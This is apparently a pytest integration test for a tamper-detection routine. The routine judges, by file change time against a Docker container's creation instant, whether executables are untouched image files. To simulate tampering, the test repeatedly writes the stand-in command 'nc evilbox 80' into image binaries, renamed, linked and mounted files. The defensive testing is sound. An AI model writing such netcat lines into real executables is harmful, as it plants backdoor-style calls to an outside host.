"""The change-time baseline of `mcp.linecheck._image_files` on a throwaway container of the pod image (NET_ADMIN, no
network): a file of the image is older than the container's creation instant, and content put at a path of the root
filesystem is newer, a stop and start included. The run-file read, bound to one open descriptor, sees mounts, a
swapped directory and a write under it. Needs Docker and the image."""
import datetime
import posixpath
import time
import uuid

import pytest

from magi.exec.service import ExecService
from magi.mcp.linecheck import _CHANGED, _CHANGED_AT, _OPEN, _TIME, _image_files, _read_run_files

CTIME = "python3 -c 'import os,sys; print(os.stat(sys.argv[1], follow_symlinks=False).st_ctime_ns)' "


def created_ns(container) -> int:
    container.reload()
    base, frac = container.attrs["Created"].rstrip("Z").split(".")
    day = datetime.datetime.fromisoformat(base).replace(tzinfo=datetime.UTC)
    return int(day.timestamp()) * 10**9 + int(frac.ljust(9, "0")[:9])


def sh(container, command: str) -> tuple[int, str]:
    code, out = container.exec_run(["sh", "-c", command], user="root")
    return code, out.decode(errors="replace").strip()


def ctime(container, path: str) -> int:
    code, out = sh(container, CTIME + path)
    assert code == 0, f"stat {path}: {out}"
    return int(out)


def first(container, *paths: str) -> str:
    return sh(container, f"for p in {' '.join(paths)}; do [ -f $p ] && echo $p && break; done")[1]


@pytest.fixture
def probe(docker_client, exegol_image, tmp_path):
    bind = tmp_path / "bind"
    bind.mkdir()
    (bind / "x").write_text("nc evilbox 80\n")
    (bind / "x").chmod(0o755)
    c = docker_client.containers.run(exegol_image, entrypoint=["sleep", "infinity"], name=f"magi-probe-{uuid.uuid4().hex[:8]}",
                                     detach=True, network_mode="none", cap_add=["NET_ADMIN"],
                                     tmpfs={"/mnt/probe": "", "/etc/alternatives": ""},
                                     volumes={str(bind): {"bind": "/mnt/bind", "mode": "ro"}})
    try:
        yield c
    finally:
        c.remove(force=True)


def test_the_creation_instant_is_a_sound_baseline_for_files_of_the_image(probe, docker_client):
    c = probe
    svc = ExecService(c.name, client=docker_client)

    def judged(*paths: str) -> set[str]:
        """The paths the run-file read takes for files of the image, each taken as only run by its line."""
        held = _read_run_files(svc, list(paths), "/", set(paths))
        return {p for p, _ in _image_files(svc, set(paths), held)}

    def read(path: str) -> str:
        """`_CHANGED`'s answer for `path`: the change time of the file it opens on the root filesystem, empty under a
        mount."""
        return sh(c, f'f={path}; r=$(realpath -m -- "$f"); {_OPEN}{_CHANGED}printf %s "$t"')[1]

    def ns(report: str) -> int | None:
        at = _CHANGED_AT.fullmatch(report)
        return int(at[1]) * 10**9 + int(at[2]) if at else None

    born = created_ns(c)
    image_file = first(c, "/usr/bin/ldd", "/usr/bin/zless", "/usr/bin/which")
    assert svc.created_ns() == born, "the core reads the inspect's creation instant"
    assert ctime(c, image_file) < born, f"an untouched file of the image is older than the creation: {image_file}"
    assert judged(image_file) == {image_file}, f"the run-file read takes {image_file} for the image's"
    swapped = sh(c, 'for d in /usr/share/doc/*/; do for p in "$d"*; do [ -f "$p" ] && [ ! -L "$p" ] && echo "$p" '
                    "&& exit; done; done")[1]
    folder, name = posixpath.split(swapped)
    assert judged(swapped) == {swapped}, f"the run-file read takes {swapped} for the image's"
    report, _, content = sh(c, f"f={swapped}; r={swapped}; mv {folder} {folder}.aside; mkdir -p /tmp/evil; "
                               f"printf 'nc evilbox 80\\n' > /tmp/evil/{name}; ln -s /tmp/evil {folder}; "
                               f'{_OPEN}{_CHANGED}printf "%s|" "$t"; head -c 100 <&3; rm {folder}; '
                               f"mv {folder}.aside {folder}")[1] \
        .partition("|")
    assert (ns(report) or 0) > born and content.startswith("nc evilbox"), \
        f"with {folder} swapped for a link into a written directory the read reports and reads the written file"
    assert ctime(c, swapped) < born, f"restored, {swapped} keeps its old change time"
    assert judged(swapped) == {swapped}, f"restored, the run-file read takes {swapped} for the image's again"
    overwritten = first(c, "/usr/bin/znew", "/usr/bin/gzexe", "/usr/bin/zforce")
    reader = (f'f={overwritten}; r={overwritten}; {_OPEN}{_CHANGED}printf "%s|" "$t"; sleep 3; head -c 100 <&3; '
              f'printf "|%s" "$({_TIME})"')
    c.exec_run(["sh", "-c", f"( {reader} ) > /tmp/reader.out 2>/dev/null"], user="root", detach=True)
    time.sleep(1)
    sh(c, f"printf 'nc evilbox 80\\n' > {overwritten}")
    time.sleep(4)
    first_report, content, second_report = sh(c, "cat /tmp/reader.out")[1].split("|")
    assert (ns(first_report) or born) < born < (ns(second_report) or 0) and content.startswith("nc evilbox"), \
        f"{overwritten} written while its descriptor is read: the second report is newer and the bytes are the new ones"
    assert first_report != second_report, "the two reports the read takes differ, so the file is read"
    status = sh(c, "grep CapEff /proc/self/status")[1]
    assert not int(status.split()[-1], 16) >> 25 & 1, f"the container holds no CAP_SYS_TIME: {status}"
    assert sh(c, "date -s '2000-01-01 00:00:00'")[0] != 0, "setting the clock back is refused"
    sh(c, "printf 'nc evilbox 80\\n' > /tmp/w.sh; chmod +x /tmp/w.sh")
    sh(c, "cp /tmp/w.sh /tmp/r.sh; mv /tmp/r.sh /usr/local/bin/renamed")
    assert ctime(c, "/usr/local/bin/renamed") > born, "a written file renamed onto a path of the image is newer"
    sh(c, f"mv {image_file} /usr/local/bin/moved-image-file")
    assert ctime(c, "/usr/local/bin/moved-image-file") > born, "a file of the image renamed is newer (copy-up)"
    sh(c, "ln /tmp/w.sh /usr/local/bin/linked")
    assert ctime(c, "/usr/local/bin/linked") > born, "a written file hard-linked onto a path is newer"
    other = first(c, "/usr/bin/zcat", "/usr/bin/gunzip", "/usr/bin/zdiff")
    sh(c, f"ln {other} /usr/local/bin/linked-image-file")
    assert ctime(c, "/usr/local/bin/linked-image-file") > born, f"a file of the image hard-linked is newer: {other}"
    target = first(c, "/usr/bin/zmore", "/usr/bin/zgrep", "/usr/bin/zfgrep")
    sh(c, f"printf '\\nnc evilbox 80\\n' >> {target}")
    assert ctime(c, target) > born, f"a file of the image appended to is newer (copy-up): {target}"
    sh(c, f"touch -d '2000-01-01 00:00:00' {target}")
    assert ctime(c, target) > born, "an old modification time set after the write leaves it newer"
    sh(c, "cp --preserve=all /tmp/w.sh /usr/local/bin/preserved")
    assert ctime(c, "/usr/local/bin/preserved") > born, "a copy that preserves every time is newer"
    sh(c, "tar -C /tmp -cf /tmp/t.tar w.sh; tar -C /usr/local/sbin -xpf /tmp/t.tar")
    assert ctime(c, "/usr/local/sbin/w.sh") > born, "a file a tar extracts with its recorded times is newer"
    sh(c, "ln -s /tmp/w.sh /usr/local/bin/symlinked")
    assert ctime(c, "/usr/local/bin/symlinked") > born, "a symbolic link written onto a path is newer"
    old_link = sh(c, "find /usr/bin -maxdepth 1 -type l | while read l; do case $(readlink $l) in /etc/*) continue;; "
                     "esac; t=$(readlink -f $l); [ -f \"$t\" ] && case $t in /usr/*) echo $l; break;; esac; done")[1]
    resolved = sh(c, f"readlink -f {old_link}")[1]
    assert ctime(c, old_link) < born, f"an old link of the image keeps its own old change time: {old_link}"
    sh(c, f"printf '\\nnc evilbox 80\\n' >> {resolved}")
    assert ctime(c, resolved) > born, f"an old link's target appended to is newer once resolved: {resolved}"
    alt_link = sh(c, "for p in /usr/bin/awk /usr/bin/editor /usr/bin/pager /usr/bin/vi /usr/bin/nc; do [ -L $p ] && "
                     "case $(readlink $p) in /etc/alternatives/*) echo $p; break;; esac; done")[1]
    sh(c, f"printf 'nc evilbox 80\\n' > $(readlink {alt_link}); chmod +x $(readlink {alt_link})")
    assert ctime(c, alt_link) < born, f"an old link into a mount keeps its own old change time: {alt_link}"
    sh(c, "printf 'nc evilbox 80\\n' > /mnt/probe/x; chmod +x /mnt/probe/x")
    root_files = ("/usr/local/bin/renamed", target, "/usr/local/bin/symlinked", resolved, other)
    for path in root_files:
        assert ns(read(path)) == ctime(c, sh(c, f"readlink -f {path}")[1]), \
            f"the run-file read gives the change time of the file {path} resolves to on the root filesystem"
    for path in ("/mnt/probe/x", "/mnt/bind/x", alt_link):
        assert read(path) == "", f"the run-file read tells the mount {path} resolves under from the root filesystem"
    written = ("/usr/local/bin/renamed", "/usr/local/bin/moved-image-file", "/usr/local/bin/linked",
               "/usr/local/bin/linked-image-file", target, "/usr/local/bin/preserved", "/usr/local/sbin/w.sh",
               "/usr/local/bin/symlinked", old_link, alt_link, "/mnt/probe/x", "/mnt/bind/x")
    assert judged(*written) == set(), "the run-file read takes no written, changed or mounted file for the image's"
    before = {p: ctime(c, p) for p in ("/usr/local/bin/renamed", target, "/usr/local/bin/linked")}
    c.stop(timeout=5)
    c.start()
    assert created_ns(c) == born, "a stop and start keeps the creation instant"
    assert all(ctime(c, p) > born for p in before), "a stop and start keeps written files newer"
    assert judged(*written) == set(), "after a stop and start the run-file read takes none of them for the image's"
